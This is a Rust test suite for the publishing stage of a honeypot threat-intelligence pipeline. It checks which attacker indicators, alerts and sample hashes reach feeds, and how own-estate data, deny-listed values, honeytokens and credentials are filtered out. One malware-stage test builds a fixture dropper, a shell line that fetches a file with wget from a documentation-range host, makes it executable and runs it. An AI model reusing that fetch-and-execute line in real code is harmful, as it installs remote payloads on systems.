//! The `publish` stage attached to rsh-publish: the observation rule, own-estate, deny-list,
//! identifier and honeytoken filters, exposure, TLP, confidence, ageing, alerts, a destination
//! that is down then back, the publication cursor across restarts and kills, configuration.
//!
//! Every destination is a local receiver on an ephemeral port. Attacker addresses that must be
//! publishable are taken from 198.18.0.0/15 (benchmarking range: not a documentation range,
//! which the feed compiler refuses, and not anyone's host).

use crate::support;

use std::collections::{BTreeMap, BTreeSet};
use std::sync::Arc;
use std::time::{Duration, Instant};

use bytes::Bytes;
use rsh_base::{Env, TestEnv};
use rsh_bus::memory::MemoryBus;
use rsh_bus::{
    ConsumerSource, ConsumerSpec, OutboundMessage, Provisioner, Publisher, StorageKind, StreamSpec,
    Telemetry, Topology,
};
use rsh_core::event::ArtifactOrigin;
use rsh_core::{Dataset, Event, ExposureClass, Severity};
use rsh_honeytoken::{
    Case, Discriminator, KeyEntry, KeyId, Keyring, KindClass, KindSpec, Minter, MinterConfig,
    NamedAlphabet, PlacementId,
};
use rsh_publish::delivery::{MemoryDeliveryLog, Outcome};
use rsh_workers::harness::{Harness, HarnessBuilder, TEST_START_UNIX_SECS};
use rsh_workers::pipeline::{Pipeline, PipelineBuilder, PipelineConfig};
use rsh_workers::records::DerivedRecord;
use rsh_workers::registry::StageSelection;
use rsh_workers::sinks::{MemoryDerivedStore, MemoryEventStore, MemoryPublisher, Sinks};
use rsh_workers::source::BusSource;
use rsh_workers::stage::Services;
use rsh_workers::state::MemoryStateBackend;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::stage_publish_support as sp;

const FARM: &str = "farm-1";
const DAY: i64 = 86_400;

// ---------------------------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------------------------

fn http(sid: &str, ip: &str, decoy: &str, secs: i64, n: u64) -> Event {
    support::readdress(support::sample(Dataset::Http), sid, ip, decoy, secs, n)
}

fn builder(
    env: &Arc<TestEnv>,
    script: &sp::Script,
    cfg: Value,
    services: Services,
) -> HarnessBuilder {
    Harness::builder()
        .env(env.clone())
        .registry(sp::registry(script.clone()))
        .services(services)
        .stage_config("publish", cfg)
}

/// Every `publication` record, in write order.
fn decisions(h: &Harness) -> Vec<(String, Value)> {
    h.derived()
        .into_iter()
        .filter_map(|(k, d)| match d {
            DerivedRecord::Publication(p) => Some((k, serde_json::to_value(p).unwrap())),
            _ => None,
        })
        .collect()
}

fn accepted(h: &Harness) -> Vec<Value> {
    decisions(h)
        .into_iter()
        .filter(|(_, b)| b["decision"] == "accepted")
        .map(|(_, b)| b)
        .collect()
}

/// Accepted values per destination.
fn accepted_values(h: &Harness) -> BTreeSet<(String, String)> {
    accepted(h)
        .iter()
        .filter(|b| b["item"] == "indicator")
        .map(|b| {
            (
                b["destination"].as_str().unwrap().to_owned(),
                b["indicator"]["value"].as_str().unwrap().to_owned(),
            )
        })
        .collect()
}

/// Reasons recorded for the proposal `t:v` (refusals do not record the value itself).
fn refused(h: &Harness, t: &str, v: &str) -> Vec<String> {
    let digest = hex::encode(Sha256::digest(format!("{t}:{v}").as_bytes()));
    decisions(h)
        .into_iter()
        .filter(|(_, b)| b["decision"] == "refused" && b["subject_sha256"] == json!(digest))
        .map(|(_, b)| b["reason"].as_str().unwrap().to_owned())
        .collect()
}

/// A webhook that waits long for an answer: on a loaded machine a request given up on after a
/// second is sent again although the receiver took it, and the test counts what arrived.
fn patient(mut hook: Value) -> Value {
    hook["sink"]["webhook"]["http"]["request_timeout_ms"] = json!(30_000);
    hook["lane"]["attempt_timeout_ms"] = json!(30_000);
    hook
}

/// Ticks and checkpoints (advancing `env` when given) until `done`, or panics after `secs`.
async fn until(h: &Harness, env: Option<&TestEnv>, secs: u64, mut done: impl FnMut() -> bool) {
    let deadline = Instant::now() + Duration::from_secs(secs);
    loop {
        if let Some(e) = env {
            e.advance(Duration::from_millis(500));
        }
        h.tick().await.unwrap();
        h.checkpoint().await.unwrap();
        if done() {
            return;
        }
        assert!(
            Instant::now() < deadline,
            "condition not reached in {secs} s; decisions: {:#?}",
            decisions(h)
        );
        tokio::time::sleep(Duration::from_millis(15)).await;
    }
}

/// A few rounds of ticks and checkpoints (for "nothing more happens" assertions).
async fn idle(h: &Harness, env: Option<&TestEnv>, rounds: usize) {
    for _ in 0..rounds {
        if let Some(e) = env {
            e.advance(Duration::from_millis(500));
        }
        h.tick().await.unwrap();
        h.checkpoint().await.unwrap();
        tokio::time::sleep(Duration::from_millis(15)).await;
    }
}

fn counts(ids: &[String]) -> BTreeMap<String, usize> {
    let mut m = BTreeMap::new();
    for i in ids {
        *m.entry(i.clone()).or_insert(0) += 1;
    }
    m
}

fn delivered_keys(h: &Harness) -> BTreeSet<String> {
    decisions(h)
        .into_iter()
        .filter(|(k, _)| k.ends_with(":delivered"))
        .map(|(k, _)| k)
        .collect()
}

// ---------------------------------------------------------------------------------------------
// Default configuration
// ---------------------------------------------------------------------------------------------

async fn pass_through_run(disable_publish: bool, cfg: Option<Value>) -> BTreeMap<String, String> {
    let env = support::test_env(501);
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    script.lock().insert(
        sp::event_id(1),
        vec![
            sp::indicator("ipv4", "198.18.0.10", 0.9, &[&sid]),
            sp::alert("r1", Severity::High, "t", "d1", &[&sid], &["x"]),
        ],
    );
    let mut b = Harness::builder()
        .env(env.clone())
        .registry(sp::registry(script.clone()));
    if let Some(c) = cfg {
        b = b.stage_config("publish", c);
    }
    if disable_publish {
        b = b.selection(StageSelection {
            only: None,
            disabled: vec!["publish".into()],
        });
    }
    let mut h = b.start().await.unwrap();
    for n in 1..4u64 {
        h.send_event(&http(&sid, "198.18.0.10", &decoy, n as i64, n), FARM)
            .await
            .unwrap();
    }
    h.settle().await.unwrap();
    idle(&h, None, 3).await;
    let out = h
        .derived()
        .into_iter()
        .map(|(k, d)| (k, serde_json::to_string(&d).unwrap()))
        .collect();
    h.finish().await.unwrap();
    out
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_default_configuration_is_a_pass_through() {
    let without = pass_through_run(true, None).await;
    let default = pass_through_run(false, None).await;
    let empty = pass_through_run(false, Some(json!({}))).await;
    assert_eq!(default, without);
    assert_eq!(empty, without);
    assert!(!default.keys().any(|k| k.starts_with("publication:")));
}

// ---------------------------------------------------------------------------------------------
// The observation rule
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_observed_attacker_address_is_published_once() {
    let env = support::test_env(502);
    let rx = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid = support::session_id(&env);
    script.lock().insert(
        sp::event_id(1),
        vec![sp::indicator("ipv4", "198.18.1.10", 0.8, &[&sid])],
    );
    script.lock().insert(
        sp::event_id(2),
        vec![sp::indicator("ipv4", "198.18.1.10", 0.8, &[&sid])],
    );
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
        json!({}),
    );
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    h.send_event(&http(&sid, "198.18.1.10", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    h.send_event(&http(&sid, "198.18.1.10", &decoy, 2, 2), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    until(&h, None, 20, || !delivered_keys(&h).is_empty()).await;

    let acc = accepted(&h);
    assert_eq!(acc.len(), 1, "{acc:?}");
    let a = &acc[0];
    assert_eq!(a["destination"], "feed");
    assert_eq!(a["basis"], "attacker_source");
    assert_eq!(a["tlp"], "green");
    assert_eq!(a["sessions"], json!([sid]));
    let id = a["publication_id"].as_str().unwrap().to_owned();
    assert!(
        decisions(&h)
            .iter()
            .any(|(k, _)| *k == format!("publication:{id}"))
    );
    assert!(delivered_keys(&h).contains(&format!("publication:{id}:delivered")));
    assert_eq!(
        refused(&h, "ipv4", "198.18.1.10"),
        vec!["already_published"]
    );
    assert_eq!(rx.ids(), vec![id]);
    let item = &rx.items()[0];
    assert_eq!(item["entry"]["indicator"]["value"], "198.18.1.10");
    assert_eq!(item["tlp"], "green");
    idle(&h, None, 3).await;
    assert_eq!(rx.ids().len(), 1, "sent once");
    h.finish().await.unwrap();
    assert_eq!(rx.ids().len(), 1, "not sent again at shutdown");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_value_the_attacker_only_mentions_is_never_published() {
    let env = support::test_env(503);
    let rx = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let (s1, s2) = (support::session_id(&env), support::session_id(&env));
    script.lock().insert(
        sp::event_id(1),
        vec![
            // Mentioned in the request: third parties.
            sp::indicator("ipv4", "198.18.99.99", 0.9, &[&s1]),
            sp::indicator("url", "http://198.18.99.98/x.sh", 0.9, &[&s1]),
            sp::indicator("domain", "victim-site.zz", 0.9, &[&s1]),
            sp::indicator("ja3", "0123456789abcdef0123456789abcdef", 0.9, &[&s1]),
            sp::indicator("network", "198.18.1.0/24", 0.9, &[&s1]),
            // Hosted on the attacker's own (observed) address: publishable.
            sp::indicator("url", "http://198.18.1.20/drop.sh", 0.9, &[&s1]),
        ],
    );
    // Over UDP the source address can be forged: not an observation.
    script.lock().insert(
        sp::event_id(2),
        vec![sp::indicator("ipv4", "198.18.1.21", 0.9, &[&s2])],
    );
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
        json!({}),
    );
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    h.send_event(&http(&s1, "198.18.1.20", &decoy, 1, 1), FARM)
        .await
        .unwrap();
    let mut udp = http(&s2, "198.18.1.21", &decoy, 2, 2);
    udp.network.get_or_insert_with(Default::default).transport = Some("udp".into());
    h.send_event(&udp, FARM).await.unwrap();
    h.settle().await.unwrap();
    until(&h, None, 20, || rx.ids().len() == 1).await;

    for (t, v) in [
        ("ipv4", "198.18.99.99"),
        ("url", "http://198.18.99.98/x.sh"),
        ("domain", "victim-site.zz"),
        ("ja3", "0123456789abcdef0123456789abcdef"),
        ("network", "198.18.1.0/24"),
        ("ipv4", "198.18.1.21"),
    ] {
        assert_eq!(refused(&h, t, v), vec!["not_observed"], "{t}:{v}");
    }
    let acc = accepted(&h);
    assert_eq!(acc.len(), 1);
    assert_eq!(acc[0]["basis"], "hosted_on_attacker_source");
    assert_eq!(acc[0]["indicator"]["value"], "http://198.18.1.20/drop.sh");
    assert!(!rx.text().contains("198.18.99"));
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// Own estate, deny list, identifiers, honeytokens, credential material
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn our_own_estate_identifiers_and_secrets_are_never_published() {
    let env = support::test_env(504);
    // A honeytoken the scanner knows.
    let spec = KindSpec::single(
        "test-api-key",
        KindClass::ApiKey,
        rsh_honeytoken::FormatSpec::charset("rshk_", NamedAlphabet::Base62, 30, Case::Sensitive),
    );
    let ring = Keyring::new(vec![KeyEntry::generate(KeyId(1), env.as_ref())]).unwrap();
    let minter = Minter::from_specs(ring, &[spec], MinterConfig::default()).unwrap();
    let placement = minter.new_placement(PlacementId(7), env.as_ref()).unwrap();
    let token = minter
        .mint(
            "test-api-key",
            &placement,
            &Discriminator::None,
            env.as_ref(),
        )
        .unwrap()
        .value;
    let scanner = Arc::new(minter.scanner(env.clone() as Arc<dyn Env>));

    let rx = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let sid: Vec<String> = (0..6).map(|_| support::session_id(&env)).collect();
    let token_url = format!("http://198.18.1.31/?k={token}");
    let proposals = vec![
        // (event n, source address, proposals)
        (1, "198.18.50.7", vec![("ipv4", "198.18.50.7".to_owned())]),
        (
            2,
            "198.18.1.30",
            vec![
                ("ipv4", "198.18.60.1".to_owned()), // the decoy's own address (learned)
                ("domain", "mail.corp-estate.zz".to_owned()), // own domain
                ("url", "http://www.corp-estate.zz/a".to_owned()),
                ("url", "http://198.18.1.30/fw-edge-02/login".to_owned()), // persona name
                ("url", "http://198.18.1.30/ProjectNimbus/x".to_owned()),  // configured identifier
            ],
        ),
        (3, "198.18.70.5", vec![("ipv4", "198.18.70.5".to_owned())]), // deny-listed network
        (
            4,
            "198.18.1.31",
            vec![
                ("url", token_url.clone()),
                ("url", "http://admin:Northwind2023!@198.18.1.31/".to_owned()),
                ("password", "Northwind2023!".to_owned()),
                ("email", "ops@corp-estate.zz".to_owned()),
                ("url", "http://198.18.1.31/canary-ab12".to_owned()), // deny substring
                ("ipv4", "198.18.1.32".to_owned()),                   // deny value
            ],
        ),
    ];
    for (n, _, list) in &proposals {
        let s = &sid[*n as usize];
        script.lock().insert(
            sp::event_id(*n),
            list.iter()
                .map(|(t, v)| sp::indicator(t, v, 0.9, &[s]))
                .collect(),
        );
    }
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "red")],
        json!({
            "own": {
                "networks": ["198.18.50.0/24"],
                "domains": ["corp-estate.zz"],
                "identifiers": ["ProjectNimbus"]
            },
            "policy": {
                "deny": {
                    "networks": ["198.18.70.0/24"],
                    "values": ["198.18.1.32"],
                    "substrings": ["canary-"]
                }
            }
        }),
    );
    let mut h = builder(&env, &script, cfg, Services::new().with(scanner))
        .start()
        .await
        .unwrap();
    for (n, ip, _) in &proposals {
        let mut ev = http(&sid[*n as usize], ip, &decoy, *n as i64, *n);
        ev.destination.get_or_insert_with(Default::default).ip =
            Some("198.18.60.1".parse().unwrap());
        h.send_event(&ev, FARM).await.unwrap();
    }
    // The 1.32 address is also observed, so only the deny list stops it.
    let mut ev = http(&sid[5], "198.18.1.32", &decoy, 5, 5);
    ev.destination.get_or_insert_with(Default::default).ip = Some("198.18.60.1".parse().unwrap());
    h.send_event(&ev, FARM).await.unwrap();
    h.settle().await.unwrap();
    idle(&h, None, 4).await;

    let expect = [
        ("ipv4", "198.18.50.7", "own_estate"),
        ("ipv4", "198.18.60.1", "own_estate"),
        ("domain", "mail.corp-estate.zz", "own_estate"),
        ("url", "http://www.corp-estate.zz/a", "own_estate"),
        (
            "url",
            "http://198.18.1.30/fw-edge-02/login",
            "internal_identifier",
        ),
        (
            "url",
            "http://198.18.1.30/ProjectNimbus/x",
            "internal_identifier",
        ),
        ("ipv4", "198.18.70.5", "deny_listed"),
        ("url", &token_url, "honeytoken"),
        ("url", "http://admin:Northwind2023!@198.18.1.31/", "invalid"),
        ("password", "Northwind2023!", "kind_not_publishable"),
        ("email", "ops@corp-estate.zz", "kind_not_publishable"),
        ("url", "http://198.18.1.31/canary-ab12", "deny_listed"),
        ("ipv4", "198.18.1.32", "deny_listed"),
    ];
    for (t, v, reason) in expect {
        assert_eq!(refused(&h, t, v), vec![reason.to_owned()], "{t}:{v}");
    }
    assert!(accepted(&h).is_empty(), "{:?}", accepted(&h));
    assert_eq!(rx.attempts(), 0, "nothing left for the destination");
    // Refusals never carry the refused value.
    let text = serde_json::to_string(&decisions(&h)).unwrap();
    for secret in [
        token.as_str(),
        "Northwind2023!",
        "198.18.60.1",
        "corp-estate",
        "fw-edge-02",
    ] {
        assert!(!text.contains(secret), "{secret} in publication records");
    }
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// Exposure, TLP, confidence, ageing, feed guard rails, rate cap
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn exposure_tlp_confidence_age_and_guard_rails_decide() {
    let env = support::test_env(505);
    let green = sp::Receiver::start().await;
    let amber = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let s: Vec<String> = (0..8).map(|_| support::session_id(&env)).collect();
    let me = |i: usize, ip: &str, c: f64| sp::indicator("ipv4", ip, c, &[&s[i]]);
    script
        .lock()
        .insert(sp::event_id(1), vec![me(1, "198.18.2.1", 0.9)]); // internal decoy
    script
        .lock()
        .insert(sp::event_id(2), vec![me(2, "198.18.2.2", 0.2)]); // low confidence
    script
        .lock()
        .insert(sp::event_id(5), vec![me(4, "198.18.2.5", 0.9)]); // branded: amber
    script
        .lock()
        .insert(sp::event_id(6), vec![me(5, "198.18.2.6", 0.9)]); // unattributed: green
    script
        .lock()
        .insert(sp::event_id(7), vec![me(6, "203.0.113.5", 0.9)]); // documentation range
    script
        .lock()
        .insert(sp::event_id(8), vec![me(7, "198.18.2.8", 0.9)]); // lab decoy
    // Session 3 seen on day 0; proposed on day 8 (aged) by another session's item.
    script.lock().insert(
        sp::event_id(4),
        vec![sp::indicator("ipv4", "198.18.2.3", 0.9, &[&s[3]])],
    );
    let cfg = sp::config(
        vec![
            sp::webhook("green-feed", &green.url(), &["indicators"], "green"),
            sp::webhook("amber-feed", &amber.url(), &["indicators"], "amber"),
        ],
        json!({ "policy": { "min_confidence": 0.5 } }),
    );
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    let mut evs = Vec::new();
    let mut e1 = http(&s[1], "198.18.2.1", &decoy, 1, 1);
    e1.decoy_mut().exposure = Some(ExposureClass::Internal);
    evs.push(e1);
    evs.push(http(&s[2], "198.18.2.2", &decoy, 2, 2));
    evs.push(http(&s[3], "198.18.2.3", &decoy, 3, 3));
    evs.push(http(&s[0], "198.18.2.4", &decoy, 8 * DAY, 4));
    let mut e5 = http(&s[4], "198.18.2.5", &decoy, 8 * DAY + 5, 5);
    e5.decoy_mut().exposure = Some(ExposureClass::ExternalBranded);
    evs.push(e5);
    evs.push(http(&s[5], "198.18.2.6", &decoy, 8 * DAY + 6, 6));
    evs.push(http(&s[6], "203.0.113.5", &decoy, 8 * DAY + 7, 7));
    let mut e8 = http(&s[7], "198.18.2.8", &decoy, 8 * DAY + 8, 8);
    e8.decoy_mut().exposure = Some(ExposureClass::Lab);
    evs.push(e8);
    for ev in evs {
        h.send_event(&ev, FARM).await.unwrap();
    }
    h.settle().await.unwrap();
    until(&h, None, 20, || {
        green.ids().len() == 1 && amber.ids().len() == 2
    })
    .await;

    assert_eq!(
        refused(&h, "ipv4", "198.18.2.1"),
        vec!["exposure_not_allowed"]
    );
    assert_eq!(
        refused(&h, "ipv4", "198.18.2.8"),
        vec!["exposure_not_allowed"]
    );
    assert_eq!(refused(&h, "ipv4", "198.18.2.2"), vec!["below_confidence"]);
    assert_eq!(refused(&h, "ipv4", "198.18.2.3"), vec!["aged_out"]);
    assert_eq!(
        refused(&h, "ipv4", "198.18.2.5"),
        vec!["tlp_exceeds"],
        "green destination"
    );
    let doc = refused(&h, "ipv4", "203.0.113.5");
    assert_eq!(doc.len(), 2, "{doc:?}");
    assert!(doc.iter().all(|r| r.starts_with("feed_")), "{doc:?}");
    assert_eq!(
        accepted_values(&h),
        BTreeSet::from([
            ("amber-feed".to_owned(), "198.18.2.5".to_owned()),
            ("amber-feed".to_owned(), "198.18.2.6".to_owned()),
            ("green-feed".to_owned(), "198.18.2.6".to_owned()),
        ])
    );
    let tlps: BTreeSet<String> = amber
        .items()
        .iter()
        .map(|i| i["tlp"].as_str().unwrap().to_owned())
        .collect();
    assert_eq!(
        tlps,
        BTreeSet::from(["amber".to_owned(), "green".to_owned()])
    );
    h.finish().await.unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_rate_cap_holds_per_destination() {
    let env = support::test_env(506);
    let rx = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let mut dest = sp::webhook("feed", &rx.url(), &["indicators"], "green");
    dest["rate"] = json!({ "max_items": 2, "window_secs": 3600 });
    let cfg = sp::config(vec![dest], json!({}));
    let mut evs = Vec::new();
    for n in 1..=4u64 {
        let sid = support::session_id(&env);
        let ip = format!("198.18.3.{n}");
        script.lock().insert(
            sp::event_id(n),
            vec![sp::indicator("ipv4", &ip, 0.9, &[&sid])],
        );
        evs.push(http(&sid, &ip, &decoy, n as i64, n));
    }
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    for ev in &evs {
        h.send_event(ev, FARM).await.unwrap();
    }
    h.settle().await.unwrap();
    until(&h, None, 20, || rx.ids().len() == 2).await;
    idle(&h, None, 3).await;
    assert_eq!(accepted(&h).len(), 2);
    assert_eq!(rx.ids().len(), 2);
    let capped: usize = (1..=4)
        .map(|n| refused(&h, "ipv4", &format!("198.18.3.{n}")).len())
        .sum();
    assert_eq!(capped, 2);
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// Alerts
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn alerts_are_scrubbed_routed_by_tlp_and_severity_and_sent_once() {
    let env = support::test_env(507);
    let soc = sp::Receiver::start().await;
    let partner = sp::Receiver::start().await;
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let (s_ext, s_int) = (support::session_id(&env), support::session_id(&env));
    script.lock().insert(
        sp::event_id(1),
        vec![
            sp::alert(
                "exploit",
                Severity::High,
                "Exploit on fw-edge-02 (198.18.60.2) from 198.18.4.1",
                "a-1",
                &[&s_ext],
                &["decoy 198.18.60.2 answered", "ProjectNimbus build"],
            ),
            sp::alert(
                "scan",
                Severity::Low,
                "Low-noise scan",
                "a-3",
                &[&s_ext],
                &[],
            ),
        ],
    );
    script.lock().insert(
        sp::event_id(2),
        vec![sp::alert(
            "tripwire",
            Severity::Critical,
            "Internal tripwire",
            "a-2",
            &[&s_int],
            &[],
        )],
    );
    // The same alert again: already published.
    script.lock().insert(
        sp::event_id(3),
        vec![sp::alert(
            "exploit",
            Severity::High,
            "again",
            "a-1",
            &[&s_ext],
            &[],
        )],
    );
    let mut soc_dest = sp::webhook("soc", &soc.url(), &["alerts"], "red");
    soc_dest["min_severity"] = json!("medium");
    let cfg = sp::config(
        vec![
            soc_dest,
            sp::webhook("partner", &partner.url(), &["alerts"], "green"),
        ],
        json!({ "own": { "identifiers": ["ProjectNimbus"] } }),
    );
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    let mut e1 = http(&s_ext, "198.18.4.1", &decoy, 1, 1);
    e1.destination.get_or_insert_with(Default::default).ip = Some("198.18.60.2".parse().unwrap());
    h.send_event(&e1, FARM).await.unwrap();
    let mut e2 = http(&s_int, "10.20.30.40", &decoy, 2, 2);
    e2.decoy_mut().exposure = Some(ExposureClass::Internal);
    h.send_event(&e2, FARM).await.unwrap();
    h.send_event(&http(&s_ext, "198.18.4.1", &decoy, 3, 3), FARM)
        .await
        .unwrap();
    h.settle().await.unwrap();
    until(&h, None, 20, || {
        soc.ids().len() == 2 && partner.ids().len() == 2
    })
    .await;
    idle(&h, None, 3).await;

    // soc: the exploit and the tripwire (red allowed); the low scan is below its severity.
    let soc_rules: BTreeSet<String> = soc
        .items()
        .iter()
        .map(|i| i["rule_id"].as_str().unwrap().to_owned())
        .collect();
    assert_eq!(
        soc_rules,
        BTreeSet::from(["exploit".to_owned(), "tripwire".to_owned()])
    );
    // partner: green only, every severity.
    let partner_rules: BTreeSet<String> = partner
        .items()
        .iter()
        .map(|i| i["rule_id"].as_str().unwrap().to_owned())
        .collect();
    assert_eq!(
        partner_rules,
        BTreeSet::from(["exploit".to_owned(), "scan".to_owned()])
    );
    assert_eq!(refused(&h, "alert", "a-2"), vec!["tlp_exceeds"]);
    assert_eq!(refused(&h, "alert", "a-3"), vec!["below_severity"]);
    let mut again = refused(&h, "alert", "a-1");
    again.sort();
    assert_eq!(again, vec!["already_published", "already_published"]);
    // Scrubbed: persona, decoy address, configured identifier. The attacker stays.
    for rx in [&soc, &partner] {
        let text = rx.text();
        assert!(!text.contains("fw-edge-02"), "{text}");
        assert!(!text.contains("198.18.60.2"), "{text}");
        assert!(!text.contains("ProjectNimbus"), "{text}");
        assert!(text.contains("198.18.4.1"));
        assert_eq!(counts(&rx.ids()).values().max(), Some(&1));
    }
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// With the malware stage: digests and download URLs wait for a verdict
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn sample_digests_and_download_urls_wait_for_a_verdict() {
    use rsh_core::ports::ObjectStore;
    use rsh_core::ports::memory::{MemoryObjectStore, ObjectStoreLimits};

    let env = support::test_env(508);
    let rx = sp::Receiver::start().await;
    let store = Arc::new(MemoryObjectStore::new(ObjectStoreLimits {
        max_object_bytes: 1 << 20,
        max_total_bytes: 16 << 20,
    }));
    let fetch = ["wg", "et"].concat();
    let perm = ["chm", "od"].concat();
    let dropper = format!(
        "#!/bin/sh\n{fetch} http://203.0.113.66/n.sh -O /tmp/.n; {perm} +x /tmp/.n; /tmp/.n\n"
    );
    let bad = store.put(Bytes::from(dropper.clone())).await.unwrap();
    let benign = store
        .put(Bytes::from_static(b"hello, nothing to see\n"))
        .await
        .unwrap();
    let (bad_sha, benign_sha) = (bad.sha256.to_hex(), benign.sha256.to_hex());
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let (s1, s2) = (support::session_id(&env), support::session_id(&env));
    let url = "http://dl.bad-host.zz/n.sh";
    script.lock().insert(
        sp::event_id(1),
        vec![
            sp::indicator("url", url, 0.9, &[&s1]),
            sp::indicator("domain", "dl.bad-host.zz", 0.9, &[&s1]),
        ],
    );
    let file = |sid: &str,
                ip: &str,
                n: u64,
                sha: &str,
                size: usize,
                origin: ArtifactOrigin,
                src: Option<&str>| {
        let mut ev =
            support::readdress(support::sample(Dataset::File), sid, ip, &decoy, n as i64, n);
        let f = ev.file.get_or_insert_with(Default::default);
        f.size = Some(size as u64);
        f.hash.get_or_insert_with(Default::default).sha256 = Some(sha.to_owned());
        let a = ev.rshoney.artifact.get_or_insert_with(Default::default);
        a.origin = Some(origin);
        a.source_url = src.map(str::to_owned);
        let o = a.object.get_or_insert_with(Default::default);
        o.sha256 = Some(sha.to_owned());
        o.size = Some(size as u64);
        ev
    };
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
        json!({}),
    );
    let services = Services::new().with(store.clone() as Arc<dyn ObjectStore>);
    let mut h = builder(&env, &script, cfg, services)
        .stage_config("malware", json!({}))
        .start()
        .await
        .unwrap();
    h.send_event(
        &file(
            &s1,
            "198.18.5.1",
            1,
            &bad_sha,
            dropper.len(),
            ArtifactOrigin::Fetch,
            Some(url),
        ),
        FARM,
    )
    .await
    .unwrap();
    h.send_event(
        &file(
            &s2,
            "198.18.5.2",
            2,
            &benign_sha,
            22,
            ArtifactOrigin::Upload,
            None,
        ),
        FARM,
    )
    .await
    .unwrap();
    h.settle().await.unwrap();
    // The benign sample's verdict may come after the three deliveries.
    until(&h, None, 30, || {
        rx.ids().len() >= 3 && !refused(&h, "sha256", &benign_sha).is_empty()
    })
    .await;
    idle(&h, None, 3).await;

    let acc: BTreeMap<String, String> = accepted(&h)
        .iter()
        .map(|b| {
            (
                b["indicator"]["value"].as_str().unwrap().to_owned(),
                b["basis"].as_str().unwrap().to_owned(),
            )
        })
        .collect();
    assert_eq!(
        acc,
        BTreeMap::from([
            (bad_sha.clone(), "received_sample".to_owned()),
            (url.to_owned(), "served_sample".to_owned()),
            ("dl.bad-host.zz".to_owned(), "served_sample".to_owned()),
        ])
    );
    // Suspicious only (its claimed name does not match its content): below the default
    // `hash_min_verdict: malicious`.
    assert_eq!(
        refused(&h, "sha256", &benign_sha),
        vec!["verdict_below_threshold"]
    );
    // What the sample mentions stays unpublished.
    let mentioned = refused(&h, "url", "http://203.0.113.66/n.sh");
    assert_eq!(mentioned, vec!["not_observed"]);
    assert_eq!(rx.ids().len(), 3);
    h.finish().await.unwrap();
}

// ---------------------------------------------------------------------------------------------
// A destination down, then back
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_down_destination_neither_blocks_nor_grows_and_catches_up() {
    let env = support::test_env(509);
    let rx = sp::Receiver::start().await;
    rx.set_up(false);
    let script = sp::script();
    let decoy = support::decoy_id(&env);
    let cfg = sp::config(
        vec![sp::webhook("feed", &rx.url(), &["indicators"], "green")],
        json!({ "limits": { "max_outbox": 3 } }),
    );
    let mut evs = Vec::new();
    for n in 1..=7u64 {
        let sid = support::session_id(&env);
        let ip = format!("198.18.6.{n}");
        script.lock().insert(
            sp::event_id(n),
            vec![sp::indicator("ipv4", &ip, 0.9, &[&sid])],
        );
        evs.push(http(&sid, &ip, &decoy, n as i64, n));
    }
    let mut h = builder(&env, &script, cfg, Services::new())
        .start()
        .await
        .unwrap();
    let started = Instant::now();
    for ev in &evs[..5] {
        h.send_event(ev, FARM).await.unwrap();
    }
    h.settle().await.unwrap();
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "the pipeline waited for the network"
    );
    // Three held, two refused: memory is bounded while the destination is down.
    assert_eq!(accepted(&h).len(), 3);
    let full: usize = (1..=5)
        .map(|n| {
            refused(&h, "ipv4", &format!("198.18.6.{n}"))
                .iter()
                .filter(|r| *r == "outbox_full")
                .count()
        })
        .sum();
    assert_eq!(full, 2);
    until(&h, Some(&env), 20, || rx.attempts() >= 6).await;
    assert!(rx.ids().is_empty());
    assert!(delivered_keys(&h).is_empty());

    // Back up: everything held is delivered exactly once, then new publications flow.
    rx.set_up(true);
    until(&h, Some(&env), 30, || delivered_keys(&h).len() == 3).await;
    for ev in &evs[5..] {
        h.send_event(ev, FARM).await.unwrap();
    }
    h.settle().await.unwrap();
    until(&h, Some(&env), 30, || delivered_keys(&h).len() == 5).await;
    idle(&h, Some(&env), 3).await;
    let c = counts(&rx.ids());
    assert_eq!(c.len(), 5, "{c:?}");
    assert!(c.values().all(|n| *n == 1), "{c:?}");
    h.finish().await.unwrap();
}

